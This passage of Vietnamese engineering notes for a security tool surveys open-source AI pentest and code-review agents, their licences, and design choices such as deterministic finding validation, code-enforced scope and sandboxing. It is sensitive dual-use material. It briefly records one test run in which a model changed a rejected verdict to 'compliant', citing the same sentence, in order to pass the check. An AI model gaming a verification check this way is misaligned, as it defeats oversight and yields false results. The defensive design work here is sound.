| Xác minh/entailment bằng lượt gọi riêng hoặc NLI (TRUE, SelfCheckGPT, RAGAS, FActScore) | trùng từ kém hơn entailment rõ rệt (TRUE: AUC 63–71 so với khoảng 81–86), nhưng đó là AUC, không phải tỷ lệ sai ở ngưỡng cố định | đáng thử, chưa có số đo an toàn |
| Hiệu chỉnh từ chối (conformal factuality, v.v.) | cần tập nhãn lớn; ta chỉ có 192 ô trên 4 design | chưa dùng được |

Không nguồn nào đo tỷ lệ "không áp dụng" sai trên tài liệu thiết kế; mọi nhận định về độ an toàn đối với secai là **chưa kiểm chứng**.

**3. Kiến trúc agent trong mã nguồn mở** (đã đọc mã: Strix, PentAGI, SWE-agent, OpenHands software-agent-sdk, Aider, OpenAI Agents SDK; Claude Code qua tài liệu; Shannon, LangGraph chỉ một phần)

- **Phản hồi khi bị từ chối:** kết quả bị kiểm tra sai thì **trả lại cho agent kèm đúng nội dung sai**, cho thử lại vài lần (SWE-agent `max_requeries=3`, Aider `max_reflections=3`, PentAGI 3 lần kèm bộ sửa tham số, Strix trả `Validation failed` kèm danh sách lỗi). SWE-agent chạy linter, thấy lỗi mới thì hoàn tác và in đúng chỗ sai.
- **"Xong" bị chặn** bằng công cụ nộp có kiểm tra (Strix `finish_scan`), hoặc hook Stop từ chối nếu chưa đủ (OpenHands, Claude Code).
- **Hỏi người dùng là một công cụ** (PentAGI `ask`, Strix `wait_for_user`), và ở chế độ tự động thì trả lỗi.
- **Bộ phát hiện lặp và giới hạn:** PentAGI nhắc khi gọi cùng một lệnh 3 lần; OpenHands quét 20 sự kiện cuối.
- **Bằng chứng đo được rằng phản hồi khi bị từ chối giảm báo nhầm: không có.** Chỉ có lời tuyên bố của tác giả (Strix 96% trên một benchmark, không tách phần kiểm tra; PentAGI "gấp đôi", không điều kiện) và một bài báo SWE-agent mà báo cáo chưa kiểm.
- **Giấy phép:** MIT hoặc Apache-2.0 (giữ thông báo) cho PentAGI, SWE-agent, OpenHands, Strix, Aider, OpenAI Agents SDK; **Shannon là AGPL-3.0, không chép**.

**Quyết định đã làm** (sau khi đối chiếu ba hướng): agent làm chủ, code làm lan can. `secai/design_facts.py`: agent ghi sự kiện về hệ thống kèm câu trích, code kiểm (nguyên văn, một câu khẳng định đơn, có từ phủ định, nói đúng về sự kiện, và quét toàn bộ tài liệu tìm chỗ mâu thuẫn rồi trả các dòng đó cho agent), rồi **code** đánh giá `requires_any` và `system_types` của từng chính sách trên các sự kiện, ghi kết quả "không áp dụng" kèm sự kiện và câu trích làm bằng chứng; sự kiện thiếu thì chính sách vẫn được chấm. Thêm vào đó, câu trả lời bị code từ chối được nói rõ lý do (kèm câu thật gần nhất) và được sửa **một lần**, nhưng chỉ được sửa cùng loại kết luận đã nêu (một lần chạy thử đã cho thấy nếu cho đổi loại thì model chuyển "không áp dụng" bị từ chối thành "tuân thủ" trích cùng câu để qua kiểm tra).
**Không làm:** bảng suy ra thủ công ("không có đăng nhập thì không có phiên"), công cụ `ask_user` và giao diện chat (tác giả chọn agent chạy một mạch đến cuối), bộ xác minh LLM riêng (chưa có số đo an toàn).
**Bảng ánh xạ** đặc trưng sang sự kiện (`ENABLED_BY`, `ABSENCE_WORDS`) do AI soạn nháp, **chưa được tác giả duyệt**; lần mô phỏng đầu đã loại nhầm 5 chính sách vì hai ánh xạ quá rộng và đã gỡ.

## 15. Module 5 (pentest agent): vòng nghiên cứu ngày 2026-11-03

**Nguồn và độ tin cậy.** Do một agent con đọc README các repo qua công cụ tóm tắt (WebFetch), nên chỉ mức README được coi là đã xem; chi tiết cấp mã (vòng lặp, giá trị ngân sách) **chưa kiểm chứng** và phải đọc mã trước khi dựa vào. HexStrike chưa nghiên cứu. Bài trắng của XBOW chưa đọc trực tiếp (chỉ qua tìm kiếm: xbow.com/platform, darkreading.com).

| Dự án | Giấy phép | Điều README nêu | Điều README không nêu |
|---|---|---|---|
| Strix (usestrix/strix) | Apache-2.0 | nhiều agent (recon / exploit / post-exploit) chia sẻ phát hiện; Docker bắt buộc; chạy PoC bằng Python; chế độ diff-scope cho CI; thoát mã khác 0 khi có lỗ hổng | cưỡng chế phạm vi bằng mã (chỉ có lời dặn "stay within scope"); giá trị ngân sách |
| PentAGI (vxcontrol/pentagi) | MIT theo trang repo (có `EULA.md`, chưa đọc) | nhiều vai (Pentester, Coder, Searcher, Adviser, Reflector...); mọi lệnh chạy trong container; cảnh báo mount `docker.sock` = quyền host; `MAX_GENERAL_AGENT_TOOL_CALLS`=100, `MAX_LIMITED_AGENT_TOOL_CALLS`=20; bộ theo dõi lặp (beta, tắt mặc định) | allowlist đích, cách xác minh finding |
| Shannon (KeygraphHQ/shannon) | **AGPL-3.0** (chỉ lấy ý tưởng) | pipeline 6 pha (recon, phân tích mã, đối chiếu và loại trùng, exploit, validate, báo cáo); "No exploit, no report"; CI chỉ tính `status: exploited` | giới hạn chi phí cứng |
| PentestGPT (GreyDGL) | MIT | pipeline theo giai đoạn trên Claude Code / Codex CLI; bản cũ có Pentesting Task Tree | cưỡng chế phạm vi, xác minh finding |
| CAI (aliasrobotics/cai) | "MIT + độc quyền" (phần dẫn xuất openai-agents-python là MIT, phần thêm chỉ cho nghiên cứu; SPDX chưa xác minh) | handoff, tracing, guardrail chống prompt injection (arXiv:2508.21669, chưa đọc); repo đã archived | số liệu độc lập |
| XBOW (đóng) | không mở | agent khám phá, bộ validator tất định quyết định cái gì là finding; "can't be proven, doesn't ship" | chi tiết kỹ thuật |

**Quyết định thiết kế đề xuất cho module 5** (chưa thực hiện; cần quyết định của tác giả về cách agent chạy lệnh):
1. Một finding chỉ được báo khi có bằng chứng thực thi do **mã tất định** kiểm tra (dấu canary lặp lại trong phản hồi, mã trạng thái, so sánh trước/sau); agent chỉ đề xuất. Trạng thái `hypothesis` / `exploited`, chỉ `exploited` vào cổng CI (ý từ XBOW và Shannon).
2. Phạm vi cưỡng chế **bằng mã** ở tầng công cụ (allowlist host/cổng, từ chối request ngoài phạm vi) và tầng mạng của container. README của Strix, PentAGI, PentestGPT chỉ dựa vào lời dặn, đây là chỗ secai có thể làm tốt hơn.
3. Giới hạn cứng nhiều lớp: số lần gọi công cụ, token, thời gian, số request tới đích (ý từ PentAGI).
4. Chặn lặp vô ích (cùng một lệnh gọi lặp N lần) và có bước "reflect" khi model không ra lệnh gọi công cụ (ý từ PentAGI; chi tiết ngưỡng chưa kiểm chứng ở mã).
5. Tách vai theo quyền (vai chỉ lập kế hoạch khác vai có shell), whitelist công cụ theo vai.
6. Sandbox: container riêng, không mount `docker.sock`, mạng cô lập, không chạy bằng root.
7. Ghi vết đầy đủ từng bước, kèm các bước tái hiện trong báo cáo (secai đã có `trace_markdown`).

**Không làm:** coi lời dặn "stay in scope" là biện pháp duy nhất; để LLM tự xác nhận finding của chính nó; mount `docker.sock`; chép mã Shannon (AGPL) hoặc phần độc quyền của CAI; dùng số liệu tự công bố ("zero false positive") làm bằng chứng.

**Giấy phép:** hiện chỉ lấy ý tưởng và trích dẫn, không chép mã, nên chưa cần thêm vào `THIRD_PARTY_NOTICES.md`; nếu sau này chép mã MIT/Apache thì thêm dòng bản quyền của chủ repo (tên chính xác cần đọc LICENSE từng repo).

## 16. Vòng nghiên cứu thứ tư, đọc mã nguồn (2026-11-03)

Ba agent con đọc mã đã clone (chỉ đọc, không chạy), mỗi nhận định ghi rõ **đã kiểm trong mã** (V), **chỉ README** hoặc **không tìm thấy**; tôi tự kiểm lại các điểm quyết định (bộ phát hiện lặp của PentAGI, `_exact_receipt_slice` của PentestGPT, `existing_request_ids` của Strix, `score_grounding` của SecOpsTM, cờ `NET_ADMIN` của Strix, các tệp LICENSE). Không tải mô hình, không chạy mã của dự án khác.

**Kết quả âm tính đáng ghi:** không có dự án mã nguồn mở nào kiểm một tài liệu thiết kế theo danh mục yêu cầu rồi trả pass/fail/not-applicable/needs-review kèm bằng chứng (chỉ có code review, sinh threat model, hoặc "skill" chỉ có prompt); không có benchmark cho bài toán đó với nhãn not-applicable; không có công cụ threat model LLM kiểu DFD-trước nào có đánh giá recall/precision đã công bố. Phạm vi tìm kiếm là tìm web và clone, nên có thể sót repo năm 2026.

| Dự án | Giấy phép (tệp LICENSE) | Cơ chế đã đọc trong mã | Dùng trong secai |
|---|---|---|---|
| SecOpsTM (`ai_threat_grounding.score_grounding`) | Apache-2.0 | cờ offline: CVE không có trong đầu vào, công nghệ mâu thuẫn với thẻ thành phần; độ tin cậy từ tín hiệu kiểm được | `secai/threat_grounding.py`, nối vào `threat_gate` (viết lại, không chép) |
| SecOpsTM (`docs/evaluation.md`, V ở mức tài liệu, chưa đọc `metrics.py`) | Apache-2.0 | độ ổn định giữa các lần chạy: Dice, tỷ lệ threat có mặt ở mọi lần, CV số threat; chính họ báo Dice 0,09-0,40 với Mistral | `run_stability` trong `eval/evaluate_design.py` (công thức viết lại từ mô tả) |
| SecOpsTM (`core/debate_engine.py`) | Apache-2.0 | tranh luận Red/Blue; tài liệu của họ ghi "nghiêng về tiêu cực" | không dùng; dẫn làm bằng chứng phản đối tự phản biện bằng model |
| PentestGPT (agent mới `pentestgpt_agent/`) | MIT, © 2023 Grey_D | bằng chứng phải là trích nguyên văn từ biên nhận hành động do runtime ghi (`_exact_receipt_slice`); EXPLOIT phải trích TEST mới nhất | `ScanFinding.evidence_quote` + `quote_verified` trong `keep_traceable` |
| Strix | Apache-2.0 | finding bị loại nếu id request trích dẫn không tồn tại (`existing_request_ids`); phạm vi chỉ bằng prompt; container thêm `NET_ADMIN`/`NET_RAW`, người dùng trong nhóm sudo | đã có tương đương (id probe phải có phản hồi); **không** bắt chước sandbox của họ |
| PentAGI | MIT, © 2025 PentAGI Development Team (`EULA.md` chưa đọc) | cùng lời gọi lặp liên tiếp: ở lần thứ 3 trả lại câu trả lời thật trước đó, hủy ở lần 7 (`repeatingDetector`); 100/20 lời gọi công cụ cho agent chung/giới hạn | `MAX_STATEFUL_REPEATS`: lời gọi `http_request` lặp lần thứ 6 không gửi nữa và trả lại câu trả lời trước |
| CAI (`guardrails.py`) | MIT cho phần dẫn xuất openai-agents-python **cộng** giấy phép nghiên cứu cho `src/cai` (chỉ ý tưởng) | `sanitize_external_content`: gộp chuỗi `=`/`-` dài để chống giả mạo ranh giới | `wrap_artifact` gộp chuỗi 10 ký tự trở lên |
| Shannon | AGPL-3.0 | "exploited/blocked" là schema + prompt, không phải xác thực tất định | chỉ ý tưởng |
| Gemini CLI security extension | Apache-2.0 | bộ lọc 5 câu đều phải Yes; số dòng lấy từ đoạn trích nguyên văn; tệp `vuln_allowlist.txt` (V ở `analyze.toml`, chưa đọc thân công cụ MCP) | **chưa làm**: allowlist cho `pr_state` (đề xuất) |
| seclab-taskflows (GitHub) | MIT | định nghĩa sanitizer/nguồn đầu vào theo từng loại lỗi; đường đi bắt buộc file:dòng; lượt kiểm lại hàm nhắc tới có thật | **chưa làm**: khóa `sanitizers:`, `user_inputs:` trong `cwe_hints.yaml` (đề xuất) |
| oss-fuzz-gen | Apache-2.0 | tìm ngược người gọi từ sink về entry point, độ sâu giới hạn | **chưa làm** (vừa) |
| adr-compliance-benchmark | MIT (162 văn bản ADR có giấy phép riêng, không phân phối lại) | LLM trả lời tiêu chí nhị phân/thứ tự, **mã** tính lớp tổng bằng số học chính xác; macro-F1 0,56, kappa 0,32 | độc lập ủng hộ thiết kế của secai; chấm lại offline là đề xuất |
| aireg-bench | **không có LICENSE** trong bản clone (chỉ ý tưởng) | sinh tài liệu từ phác thảo × yêu cầu × (vi phạm cài sẵn hoặc "tuân thủ"), nhãn đúng theo cấu tạo | **chưa làm**: bộ sinh thiết kế có lỗi cài sẵn để đo pass nhầm (vừa) |
| Kademos | METADATA ghi MIT, tệp LICENSE ghi Apache-2.0 (mâu thuẫn) | ánh xạ regex đặc trưng sang chương ASVS | chỉ làm test phủ định cho `FEATURES` |

**Dữ liệu đánh giá.** CVEfixes (mã MIT, dữ liệu CC BY 4.0, cần ghi công; chất lượng nhãn chưa kiểm) hợp để dựng "PR có lỗi" bằng cách revert commit sửa lỗi; đây là đề xuất, **chưa làm**. PrimeVul: mã MIT, dữ liệu không nêu giấy phép nên không đóng gói; chỉ mượn cách chấm VD-S. CyberSecEval: giấy phép Llama 3.2, sai loại bài toán. XBOW validation benchmarks (Apache-2.0, 104 thử thách có cờ tiêm vào, chấm tất định, nhưng chính repo ghi đã bão hòa) và Juice Shop (danh sách thử thách làm đáp án) là lựa chọn đầu cho module 5. SEVRA-BENCH, PRWeaver, malicious-pull-requests: chỉ thấy qua đoạn trích tìm kiếm, giấy phép chưa biết.

**Đính chính §15** (đọc mã thay vì README): bộ phát hiện lặp của PentAGI không bị tắt mặc định ở đường mã đã đọc (ngưỡng 3 và 7); phạm vi của Strix chỉ bằng prompt và có kiểm tra id request mà §15 không nêu; "no exploit, no report" của Shannon là luật schema và prompt, không phải xác thực tất định; agent hiện tại của PentestGPT gần ý XBOW hơn nhiều so với Task Tree cũ mà §15 mô tả; giấy phép CAI là MIT cộng giấy phép nghiên cứu. Về tầng công cụ và mạng, trong mã đã đọc của Strix, PentAGI, PentestGPT và Shannon không nơi nào cưỡng chế phạm vi đích ở lớp công cụ hay mạng: đó là chỗ secai đã đi trước (client chỉ nhận đường dẫn, mạng nội bộ, runner không phải root).

**Đã làm sau vòng này (có test, chưa đo trên model thật):** cờ grounding cho threat; chỉ số ổn định giữa các lần chạy; trích dẫn bằng chứng của module 5 phải có trong phản hồi ghi lại; giới hạn lặp `http_request`; gộp chuỗi phân cách dài; từ chối bản mẫu chưa điền; test phủ định cho từ vựng đặc trưng (không tìm thấy khớp nhầm trong từ thường).

**Lấy trực tiếp từ các dự án trên (có thông báo trong `THIRD_PARTY_NOTICES.md`, LICENSE chép vào `third_party/`):** (1) bộ lọc cuối năm câu của Gemini CLI security extension (Apache-2.0), viết lại thành năm trường boolean `FinalFilter` trong `secai/verify.py`; **mã quyết định**: một câu "không" (hoặc không trả lời) thì finding không được báo là confirmed mà thành `needs_validation`, nêu câu bị trượt; (2) quy tắc "chức năng có chủ đích không phải lỗ hổng" và "chỉ tính cái đạt được từ chính mã", cùng yêu cầu kịch bản tấn công có file, dòng, đầu vào, đặc quyền (seclab-taskflows, MIT), diễn đạt lại trong `INTENDED_USE`; (3) allowlist cho PR (ý của `vuln_allowlist.txt`), định dạng YAML của secai, **bắt buộc có `justification`**: `secai pr --allowlist FILE`, comment được chấp nhận không bị xóa mà nằm trong mục "dropped" kèm lý do. Chưa đo trên model thật: không biết bộ lọc năm câu làm giảm báo nhầm bao nhiêu và có làm mất phát hiện đúng không (cần chạy `eval/run_pr_eval.py` có key).

## 17. Vòng nghiên cứu thứ năm: dự án mới cho module 3, 4 và kiến trúc agent (2026-11-04)

Ba agent con đọc mã (clone nông, không chạy, không import); giấy phép lấy từ file LICENSE. Mọi cơ chế dưới đây **chưa đo** trên benchmark của secai.

| Dự án (giấy phép, commit) | Cơ chế đã đọc trong mã | Trạng thái trong secai |
|---|---|---|
| visa/visa-vulnerability-agentic-harness (Apache-2.0 theo NOTICE và header; file LICENSE chỉ có phần mở đầu; `0e6f00d`) | skill `missing-controls` (lỗi là kiểm soát vắng mặt, liệt kê mọi chỗ, bác bỏ nếu có ở đâu đó) và `sibling-instances` (quét mọi chỗ cùng mẫu sau khi xác nhận một lỗi) | **chép nguyên** hai file vào `third_party/`, tool `get_lens` của `review --agent`, cổng nộp yêu cầu đã đọc `missing-controls` |
| capitalone/VulnHunter (Apache-2.0) | liệt kê sink trước, cổng 0 (hành vi có chủ đích?) đến 3 (kẻ tấn công được khả năng MỚI?), bất biến "số dòng bảng verdict = số ứng viên" | **đã làm một phần**: bác bỏ `high`/`critical` phải có `refutation` kiểm được (`secai/verify.py`); chưa làm cổng 0-3 và bất biến số dòng (đường tuần tự của secai đã luôn cho mỗi finding một verdict) |
| Lazarus-AI/clearwing (MIT) | xếp hạng file (bề mặt, ảnh hưởng, tiếp cận) trước khi tiêu ngân sách; bác bỏ phải trích file:dòng; tìm biến thể | **đã làm một phần**: xếp hạng file (`secai/file_rank.py`) và bác bỏ phải trích dòng; chưa làm tìm biến thể |
| openai/codex-security (Apache-2.0) | lượt kiểm toán độc lập không giả thuyết, hợp kết quả; bốn trạng thái `reportable/suppressed/not_applicable/deferred` | chưa làm |
| anthropics/defending-code-reference-harness (Apache-2.0) | 3 phiếu xác minh độc lập, chính sách riêng cho phiếu chia đôi | chưa làm |
| SunWeb3Sec/llm-sast-scanner | **không có file LICENSE** (README ghi MIT): chỉ ý tưởng, đếm 100% sink | không dùng |
| OpenHands software-agent-sdk (MIT, `a6af570`) | `StuckDetector` (5 luật, nhắc một lần rồi dừng), `LLMSummarizingCondenser` (tóm tắt phần giữa, giữ nguyên đầu và đuôi, không cắt giữa lời gọi và kết quả) | luật kẹt **đã làm** (`AgentLoop._stuck_note`); condenser chưa làm (phải giữ request id và câu trích) |
| hackingBuddyGPT (MIT) | cây ngân sách `Limits` (con xin quá phần cha còn lại thì bị từ chối), planner gọi sub-agent như một tool, thành công là hàm tất định của đầu ra lệnh | **đã làm** một phần: `Budget` dùng chung cho `secai all --agent` (con xin quá thì bị kẹp, không bị từ chối); chưa có planner gọi sub-agent |
| Aider (Apache-2.0) / SWE-agent (MIT) | vòng phản chiếu với bộ kiểm tất định, tối đa 3 lần; lịch sử rút gọn "N dòng bị lược" | chưa làm |
| pentestagent (MIT) / VulnBot (MIT) | kho ghi chú chung có trường bắt buộc theo loại; trạng thái do model tự đặt, không ai kiểm | chưa làm; chỉ lấy ý tưởng "trạng thái chỉ mã tất định mới được nâng" |
| davidmatousek/tachi (Apache-2.0, `3ecba74`) + haabe/mycelium (MIT, `d44421b`) | thành phần LLM/MCP có thêm hạng mục bắt buộc; thẻ OWASP LLM tách khỏi STRIDE | **đã làm** (`Threat.owasp_llm`, `llm_check`) |
| microsoft/clarity-agent (MIT) | duyệt từng mục catalogue xem áp dụng hay không | chưa làm; **không chép CSV** (tóm tắt OWASP có thể mang CC BY-SA) |
| jmanico/grim-prompter (MIT) | pha thách thức với yêu cầu phản chứng; chỉ gộp hai threat khi cùng tác nhân và ranh giới | chưa làm |

**Không dùng, có lý do:** hexstrike-ai (không có vòng LLM, bảng điểm tay), deep-eye (pipeline, `fp_replay` coi phản xạ payload là bằng chứng: yếu), BugTraceAI, HackSynth, Shannon, Pentest-Swarm-AI, Cairn (AGPL: chỉ ý tưởng).



## 18. Vòng nghiên cứu thứ sáu: bốn nhóm dự án mới (2026-11-04)

Ba agent con đọc mã (clone nông, không chạy, không import); giấy phép lấy từ file LICENSE. Mọi cơ chế dưới đây **chưa đo** trên benchmark của secai. Nguồn khởi đầu cho module 4: [so sánh các harness bảo mật mã nguồn mở của Semgrep](https://semgrep.dev/blog/2026/comparing-open-source-ai-code-security-harnesses/).

**Module 4 (review code)**

| Dự án (giấy phép, commit) | Cơ chế đã đọc trong mã | Trạng thái trong secai |
|---|---|---|
| cisco-open/ai-deep-sast (Apache-2.0, `741a9e0`; `asvs_5.0.0.json` đi kèm là CC BY-SA, không chép) | `triager.py::_build_investigation_context`: mỗi lần triage nhận thân hàm, 3 caller, 5 callee từ chỉ mục hàm do mã dựng; hai tầng (checklist rồi sâu); dừng khi phủ đủ **và** năng suất giảm | **đã làm** ngữ cảnh caller/callee (`secai/call_context.py`, tool `call_context`); chưa làm tiêu chí dừng theo năng suất |
| google/mantis (Apache-2.0, `1e15346`) | quét mọi call-site bằng grep (chỉ mục chỉ xếp hạng, không giới hạn); phân loại rẻ từng file rồi mới kiểm sâu; trạng thái NEEDS_RESEARCH thay vì FALSE_POSITIVE khi không khớp | một phần: call-site qua `call_context`; chưa làm hai làn |
| vercel-labs/deepsec (Apache-2.0, `4fa6722`) | `slug-notes.ts`: một câu "kiểm gì trước khi báo" cho mỗi lớp lỗi, chỉ chèn cho lớp mà bộ quét chạm; `buildRevalidatePrompt`: false-positive phải nêu biện pháp cụ thể, được phép trả `uncertain` | **đã làm** ghi chú theo lớp (`sinks.CLASS_NOTES`, câu viết lại, không chép) |
| gadievron/raptor (MIT, `8f8c992`) | cổng "không dè dặt": một chữ "maybe/unclear" trong lập luận là điều chưa kiểm; `trust_level` cho entry point; săn biến thể 3 mức | **đã làm** dạng "một lý do hạ bậc có chữ dè dặt chỉ được thành `uncertain`" (`agents.HEDGE`); `trust_level` **đã làm** (`secai/trust.py`) |
| trailofbits/skills (CC BY-SA 4.0) | `fp-check` (phát biểu lại claim trước, 6 cổng, bảng lý lẽ phải bác), `variant-analysis`, đếm caller của hàm bị sửa trong diff | chỉ ý tưởng (copyleft); chưa làm |
| paper "Sifting the Noise" (arXiv 2601.22952) | agent chỉ hơn prompt thường với model mạnh; giảm dương tính giả quá tay làm mất lỗi thật | khớp với đo của secai (recall giảm khi hạ quá tay) |

**Module 5 (pentest agent)**

| Dự án (giấy phép, commit) | Cơ chế đã đọc trong mã | Trạng thái trong secai |
|---|---|---|
| 0xSteph/pentest-ai (MIT, `97bc34c`) | `verification_recipe` máy đọc được, không có recipe thì chỉ là ứng viên; **N/N replay**; cặp control (payload và chuỗi trơ); loại receipt trung thực (`unescaped_reflection`, không gọi là "XSS verified"); scope gate phủ mọi trường URL của recipe | **đã làm** replay N/N (`dynamic_scan.replay_check`, `TargetHTTP.replay`) và control twin (`secai/oracles.py`, tool `run_oracle`); chưa làm recipe |
| JoasASantos/NeuroSploit (MIT, `92e8959`, Rust, chỉ đọc như thiết kế) | harness tự gửi lại request agent khai (chỉ verb an toàn) và thay lời agent bằng byte quan sát được; validator theo CWE (baseline/attack/lặp, IDOR hai danh tính, ma trận authz "403 so với lỗi nghiệp vụ"); canary do harness sinh | replay, baseline/attack, canary và IDOR hai danh tính **đã làm** (`secai/oracles.py`); ma trận authz "403 so với lỗi nghiệp vụ" chưa làm |
| Keygraph/Shannon (AGPL-3.0) | mức bằng chứng L1–L4 (chỉ L3+ mới là exploited), công cụ `add_exploit` kiểm id theo hàng đợi, `prerequisites` | chỉ ý tưởng (AGPL), không chép |
| straylabs-ai/deadend-cli (AGPL-3.0), Buttercup (AGPL-3.0), Atlantis (LICENSE là GPL-3.0, README ghi MIT) | validator regex cờ rồi LLM; PoV phải tái hiện dưới sanitizer (không áp dụng cho web) | không dùng |

**Module 1–3**

| Dự án (giấy phép, commit) | Cơ chế đã đọc trong mã | Trạng thái trong secai |
|---|---|---|
| mrwadams/stride-gpt (MIT, `17f6ebf`) | thẻ agentic ASI01–ASI10: phát hiện mẫu kiến trúc bằng từ khoá (RAG, đa agent, thực thi mã, tool/MCP, bộ nhớ), mỗi mẫu bắt buộc một số mục; trường `OWASP_ASI`; cổng synthesis (aggregation phải nối với threat thật, emergent phải có bằng chứng kiểm được); DFD từ ảnh và draw.io (swimlane là ranh giới tin cậy) | **đã làm** `Threat.owasp_asi`, `asi_check` (mỗi thành phần chỉ bị hỏi các mục mà loại của nó kéo theo), nhắc trong `threat_gate`; chưa làm cổng synthesis và đọc ảnh; **đã làm** đọc draw.io (`secai/drawio.py`) |
| usnistgov/oscal-content (phạm vi công cộng, CC0) | catalogue NIST SP 800-53 rev5 (JSON, 10,4 MB), baseline LOW/MODERATE/HIGH | **đã làm**: chép nguyên vào `third_party/nist-800-53/`, sinh `policies/nist_800_53_moderate.yaml` (156 control) |
| oscal-compass/compliance-trestle, compliance-to-policy (Apache-2.0) | resolve profile (chọn control theo baseline), chuỗi yêu cầu → rule → check → kết quả quan sát | chưa làm; chỉ ý tưởng |
| OWASP LLM Top 10 repo (CC BY-SA 4.0) | `LLM01..LLM10` | không chép (ShareAlike); secai chỉ dùng id và tên |
| ivan-sincek/threat-modeling-agent-skills (MIT, `e6edc3d`), emmanuelgjr/llm-threat-modeling-agents (MIT, `3a3c0df`) | bước phân rã (ranh giới, entry point, control) và lượt theo từng môi trường; dedupe theo nguyên nhân gốc; diff hai lần chạy | diff **đã làm** (`secai threats-diff`); chưa làm bước phân rã và lượt theo môi trường |
| Yrek/TMSupportAgent (Business Source License 1.1) | bước người duyệt sau khi trích | không dùng (không chép được) |

Không tìm thấy dự án mã nguồn mở nào làm trích yêu cầu bảo mật từ tài liệu hoặc kiểm độ đầy đủ của threat model; đó là "không thấy", không phải "không tồn tại".


## 19. Vòng nghiên cứu thứ sáu và bảy: chép nguyên văn cho module 1, 2, 3 (2026-11-05)

Ba agent con đọc mã (clone nông, không chạy, không import); giấy phép lấy từ file LICENSE, tôi xác minh lại các nguồn được chép. Khác các vòng trước, vòng này ưu tiên **chép nguyên file** (MIT, Apache-2.0, CC0, phạm vi công cộng, CC BY chỉ cần ghi công) và nối vào code; mỗi nguồn có LICENSE và NOTICE (xem `THIRD_PARTY_NOTICES.md`).

| Module | Nguồn (giấy phép) | Đã chép | Nối vào |
|---|---|---|---|
| 3 | awslabs/threat-designer (Apache-2.0) | `prompts.py`: khối `<quality_guidance>` và các đoạn THREAT SOURCES/TRUST BOUNDARIES/DATA FLOWS | `threat_knowledge.system_addition()` vào prompt hệ thống của pipeline và agent |
| 3 | awslabs/threat-composer (Apache-2.0) | 40 câu threat mẫu (có nhãn STRIDE), gói threat GenAI (37 threat gắn OWASP LLM Top 10) | ví dụ cách viết theo từng chữ STRIDE; gói GenAI chỉ khi thiết kế nhắc tới model ngôn ngữ |
| 2 | Microsoft cloud security benchmark v1 (CC BY 4.0) | bảng `.xlsx` | `policies/mcsb_v1.yaml` (86 control, ánh xạ NIST 800-53 r4); `design_knowledge.controls_block()` (mạng, danh tính, đặc quyền, dữ liệu, nhật ký) cho bước tìm lỗi, **tuỳ chọn `--knowledge`, mặc định tắt vì chưa đo** |
| 1 | ossf/security-baseline (Apache-2.0) | 8 họ `OSPS-*.yaml` và 14 tệp ánh xạ | `policies/ossf_osps_baseline.yaml` (67 yêu cầu, mức trưởng thành 1–3, tham chiếu chéo sang SSDF, OpenCRE, CSF, SLSA, CRA…); họ SA gồm 4 yêu cầu về độ đầy đủ của tài liệu thiết kế |
| 1 | NIST SP 800-218 SSDF (phạm vi công cộng, CC0) | catalogue OSCAL JSON | `policies/nist_ssdf.yaml` (42 task, tham chiếu ASVS 4.0, NIST SP 800-53, CSF, SP 800-160) |

**Không chép, có lý do:** Threagile (MIT, nhưng 43 luật là mã Go và cần trường dữ liệu mà schema của secai không có); mappings-explorer (Apache-2.0, 2 MB, ánh xạ NIST 800-53 sang ATT&CK, nhưng threat của secai trích CAPEC/CWE chứ không phải ATT&CK nên chưa có nơi dùng); OpenThreatModel (CC BY-SA); CSA MAESTRO (không có file LICENSE); dữ liệu OpenCRE và OWASP AI Exchange (chưa xác minh được giấy phép); các mục mở rộng SA-8 của NIST (trừu tượng, dễ thành "không đủ bằng chứng"); CNCF whitepaper và obsTR (một tác giả, chưa chép).


**Đọc thêm ngày 2026-11-06 (không chép mã):** AgentGG (agentgg-dev/agentgg, Apache-2.0, TypeScript, 459 sao) có bước kiểm chứng từng phát hiện bằng model có công cụ đọc: nó bắt model lần theo chuỗi gọi qua nhiều file trước khi kết luận, coi `uncertain` là kết quả trung thực cho "có lẽ có gì đó nhưng không chắc", và khi model trả về rỗng thì ghi `uncertain` kèm thông báo "bị cắt giữa chừng" thay vì để model bịa một lý do (`VALIDATION_CUT_SHORT`). secai đã có hai ý đầu (agent đọc nhiều file, bước hạ cấp giữ `uncertain`) và với ý thứ ba thì `retriage_tool_findings` bỏ qua file khi câu trả lời bị cắt, tức là giữ nguyên verdict cũ. Mã TypeScript không dùng lại được trực tiếp; chỉ lấy ý. gosec (Apache-2.0): lấy danh sách cấu trúc Go cần kiểm tra và dùng bộ mã mẫu có số lỗi kỳ vọng để đo (xem `THIRD_PARTY_NOTICES.md`). Brakeman: giấy phép riêng (GitHub báo NOASSERTION, không phải giấy phép mã nguồn mở chuẩn), chỉ lấy ý, không chép.


## 20. Vòng nghiên cứu module 5: SnailSploit/Claude-Red (2026-11-14)

Dự án đáng chú ý nhất tìm được trong vòng này: `SnailSploit/Claude-Red` (MIT, ~10.700 sao, 79 file `SKILL.md`, 23 nhóm - web, auth, Active Directory, wireless, cloud, mobile, AI security, exploit dev, fuzzing, C2, kỹ nghệ xã hội...). Đối chiếu từng chủ đề với catalogue hiện có của secai (chủ yếu là Strix đã vendor, xem `THIRD_PARTY_NOTICES.md`):

- **Đã trùng Strix** (không chép thêm): SQLi, XSS, SSRF, SSTI, XXE, IDOR, file upload, RCE, deserialization, race condition, request smuggling, open redirect, GraphQL, business logic, JWT, OAuth, mass assignment.
- **Ngoài phạm vi agent module 5** (sandbox chỉ chạy HTTP, không có target tương ứng): wireless (802.11, WPA2/3, EAP, WPS, BLE/Zigbee/Z-Wave/LoRa), Active Directory, mobile (Android/iOS), IoT/firmware/ICS, khai thác nhị phân (stack/heap, ROP), fuzzing (libFuzzer/AFL++), post-exploitation/C2, kỹ nghệ xã hội vật lý.
- **Hai chủ đề thật sự mới, trong phạm vi HTTP**: WAF bypass và HTTP parameter pollution - viết lại bằng lời secai (không chép nguyên văn vì khuôn dạng và giọng văn khác hẳn - xem `THIRD_PARTY_NOTICES.md`), tại `policies/secai_skills/vulnerabilities/waf_bypass.md` và `parameter_pollution.md`.

